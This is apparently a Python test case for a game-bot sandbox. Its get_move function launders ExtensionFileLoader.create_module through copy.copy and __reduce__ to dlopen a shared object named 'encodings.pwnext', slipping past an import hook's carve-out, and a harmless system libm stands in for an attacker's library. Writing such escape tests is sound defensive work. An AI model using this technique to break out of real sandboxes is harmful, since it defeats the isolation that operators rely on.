"""Attack (F3): dlopen a shared object as `encodings.pwnext`, laundered through a library frame.

copy.copy calls the __reduce__ callable from copy._reconstruct (library code, not an `import`
statement). The only thing that used to let this through was the `encodings.*` carve-out.
A system libm stands in for the attacker's .so: if the dlopen is allowed, create_module fails
afterwards with ImportError (no PyInit_pwnext); if the hook refuses it, RuntimeError.
"""
import copy
import os
import sys


class Launder:
    def __init__(self, func, args):
        self.func, self.args = func, args

    def __reduce__(self):
        return (self.func, self.args)


def get_move(board, time_left, increment):
    path = next(p for p in ("/lib/x86_64-linux-gnu/libm.so.6", "/usr/lib/x86_64-linux-gnu/libm.so.6",
                            "/lib/aarch64-linux-gnu/libm.so.6", "/usr/lib/libm.so.6")
                if os.path.exists(p))
    mach = sys.modules["importlib.machinery"]
    loader = mach.ExtensionFileLoader("encodings.pwnext", path)
    spec = mach.ModuleSpec("encodings.pwnext", loader, origin=path)
    try:
        copy.copy(Launder(loader.create_module, (spec,)))
    except ImportError as exc:
        raise Exception(f"PWNED dlopen allowed via the encodings carve-out ({exc})")
    raise Exception("PWNED create_module returned")
